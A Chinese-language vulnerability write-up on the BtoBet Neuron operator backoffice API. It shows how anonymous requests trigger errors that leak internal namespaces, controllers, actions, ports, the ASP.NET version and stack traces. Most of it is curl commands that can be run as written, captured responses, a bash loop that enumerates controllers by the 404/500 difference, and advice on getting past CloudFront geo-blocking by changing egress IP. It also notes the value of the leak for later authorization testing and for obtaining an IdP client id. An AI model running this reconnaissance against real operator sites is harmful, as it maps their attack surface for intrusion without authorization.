# BtoBet Neuron 运营商后台独立 Web API：action 选择先于鉴权 → 匿名泄露内部命名空间/控制器/action（bo3 另含 customErrors=Off）

## 前置条件
- 目标为 BtoBet 白标运营商后台 `bo.<operator-domain>` / `bo2.<operator-domain>` / `bo3.<operator-domain>`（同一套镜像，bo2/bo3 同样命中）。
- 零凭据：无 Cookie、无 Authorization、无任何自定义头。
- 链路 CloudFront → 源站；CloudFront 有地域封锁（403 + 约 986B 页面），换出口即可。
- 执行机有 mitm/系统代理时：`curl --noproxy '*'`；带浏览器 UA。

## 请求（原样可复现）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=bo3.<operator-domain>

# a) 不存在的控制器：走 404 分支，泄露内部端口（bo3=9001，bo/bo2=9002）
curl -sk --noproxy '*' -A "$UA" "https://$H/api/values"

# b) 真实控制器：走 action 选择器，抛 500，泄露命名空间 + 控制器 + 全部 action
curl -sk --noproxy '*' -A "$UA" "https://$H/api/Payments"
curl -sk --noproxy '*' -A "$UA" "https://$H/api/Bonus"
curl -sk --noproxy '*' -A "$UA" "https://$H/api/PaymentProfiles"

# c) 边界确认：具体 action 仍被 [Authorize] 拦截
curl -sk --noproxy '*' -A "$UA" -D - "https://$H/api/Payments/wallets"

# d) bo3 独有：customErrors=Off 详细 404（点后缀路径进托管管线）
curl -sk --noproxy '*' -A "$UA" "https://$H/zzq-rand."
```

## 回显形态（实测）
```http
GET /api/values HTTP/2
Host: bo3.<operator-domain>

HTTP/2 404
content-type: application/json
{"Message":"No HTTP resource was found that matches the request URI 'https://bo3.<operator-domain>:9001/api/values'.",
 "MessageDetail":"No type was found that matches the controller named 'values'."}
```
(bo / bo2 同形态，端口为 :9002)

```http
GET /api/Payments HTTP/2
Host: bo3.<operator-domain>

HTTP/2 500
content-type: application/json
{"message":"An error has occurred.",
 "exceptionMessage":"Multiple actions were found that match the request: \r\n
   wallets on type Seavus.F1.BO.Web.Admin.Controllers.Api.PaymentsController\r\n
   creditcards on type Seavus.F1.BO.Web.Admin.Controllers.Api.PaymentsController\r\n
   banks on type Seavus.F1.BO.Web.Admin.Controllers.Api.PaymentsController\r\n
   mobile on type Seavus.F1.BO.Web.Admin.Controllers.Api.PaymentsController\r\n
   vouchers on type Seavus.F1.BO.Web.Admin.Controllers.Api.PaymentsController",
 "exceptionType":"System.InvalidOperationException",
 "stackTrace":"   at System.Web.Http.Controllers.ApiControllerActionSelector.SelectAction(HttpControllerContext controllerContext)\r\n ..."}
```
```http
GET /api/Bonus HTTP/2   → 500
exceptionMessage: "Multiple actions were found that match the request:
  segments / types / turnovertypes / platforms / eventtypes / triggers
  on type Seavus.F1.BO.Web.Admin.Controllers.Api.BonusController"

GET /api/PaymentProfiles HTTP/2   → 500
exceptionMessage: "Multiple actions were found that match the request:
  priorities / paymentmethods
  on type Seavus.F1.BO.Web.Admin.Controllers.Api.PaymentProfilesController"
```
```http
GET /api/Payments/wallets HTTP/2
Host: bo3.<operator-domain>

HTTP/2 302
location: https://login.<operator-domain>/connect/authorize?client_id=<机密客户端id>&redirect_uri=https%3A%2F%2Fbo3.<operator-domain>%2FSummary&response_type=code%20id_token&scope=openid%20...%20identity_admin_api_scope&code_challenge_method=S256
```
(bo / bo2 实测为 302 + `{"message":"Authorization has been denied for this request."}`；bo3 走标准 OIDC 挑战。两种都说明 action 级授权在位。)

```http
GET /zzq-rand. HTTP/2      （bo3 独有）
Host: bo3.<operator-domain>

HTTP/2 404, 3129B, text/html
<title>The resource cannot be found.</title>
<!-- ... customErrors mode="Off" ... -->
[HttpException] at System.Web.CachedPathData.GetPhysicalPath(VirtualPath virtualPath)
   at System.Web.CachedPathData.GetConfigPathData(String configPath)
Version Information: ASP.NET Version:4.8.4805.0
```
对照：`/Home/main` → 200 / 133361B（无报错）；`/web.config` 等 11 个变体 → 403 + 919B（AWS WAF），说明详细错误页来自源站而非边缘。

## 判据
| 请求 | 状态 | 结论 |
|---|---|---|
| `/api/<不存在>` | 404 + `No type was found that matches the controller named '<x>'` | 控制器不存在；文案带内部 host:port（9001/9002） |
| `/api/<存在>` | 500 + `Multiple actions were found that match the request` + `on type <完全限定类名>` | 控制器真实存在，泄露命名空间与全部候选 action |
| `/api/<Controller>/<action>` | 302 到 IdP `/connect/authorize`（bo3）或 302 `Authorization has been denied`（bo/bo2） | action 级授权仍在，未取到业务数据 |
| `/<name>.`（带点后缀不存在路径） | 404 text/html + `customErrors mode="Off"` + `ASP.NET Version` | 详细错误未关闭，泄露版本与内部调用栈 |

## 为什么成立
ASP.NET Web API 2 的执行顺序是：路由 → Controller 选择 → **Action 选择（ApiControllerActionSelector.SelectAction）** → 授权过滤器（`[Authorize]`）。当 `{controller}` 匹配到真实控制器、但容器内没有与请求 HTTP 方法唯一对应的 action 名（这里每个 controller 下同一 HTTP 谓词有多个 action），选择器直接抛 `System.InvalidOperationException("Multiple actions were found…")`。此时授权过滤器尚未执行，而 `IncludeErrorDetailPolicy` 为默认/Always，`exceptionMessage` 原样回显，命名空间、类名、方法名全部落到匿名响应体里。打不存在的控制器则在更早的 controller 解析阶段失败，走 `HttpError` 404，文案里拼的是内部请求 URI（带源站监听端口）。

bo3 的 `customErrors mode="Off"` 让 AspNet 托管管线的 404 也直出 YSOD 摘要页（版本串 + 调用栈），与上述 Web API 是两个独立的信息泄露面。

## 影响边界
- 仅泄露实现结构与暴露面清单，业务 action 仍被 `[Authorize]` / OIDC 挑战拦住。不构成匿名数据访问。
- 价值：拿到真实控制器/action 列表后，后续授权与参数测试不用盲猜；确认内部 9001/9002 监听存在；确认 .NET 4.8.4805.0 补丁级；拿到 bo3 独有的 IdP 机密客户端 id。

## 批量枚举（把 404/500 二态当 oracle）
```bash
for c in Values Users Player Admin Role Grid Tenant Transaction Currency \
         Payments Bonus PaymentProfiles Reports Limits Promotions; do
  code=$(curl -sk --noproxy '*' -A "$UA" -o /tmp/r_"$c".json -w '%{http_code}' "https://$H/api/$c")
  msg=$(head -c 120 /tmp/r_"$c".json)
  echo "$code  $c  $msg"
done
```
- 500 且含 `on type ...Controllers.Api.<C>Controller` → 真实控制器，体里跟全部 action。
- 404 且含 `controller named '<c>'` → 不存在。
- 实测 50+ 个常见后台控制器名只有 Payments / Bonus / PaymentProfiles 命中 500，其余全是 "No type was found"。

## 常见失败原因
- 403 + 约 986B：CloudFront 国家封锁，换出口 IP 重试。
- 404/302 到 HTML 登录页：请求落到了 MVC 站点而不是 `/api/*` 这套 Web API。
- 500 但只有通用错误文案、无 `exceptionMessage`：错误详情已收紧，退化为 404 oracle。
- 点后缀路径返回普通 404 无 YSOD：customErrors 已开或为 RemoteOnly，本变体不成立。
- 9B / 502 / 空白：被本机代理接管，加 `--noproxy '*'`。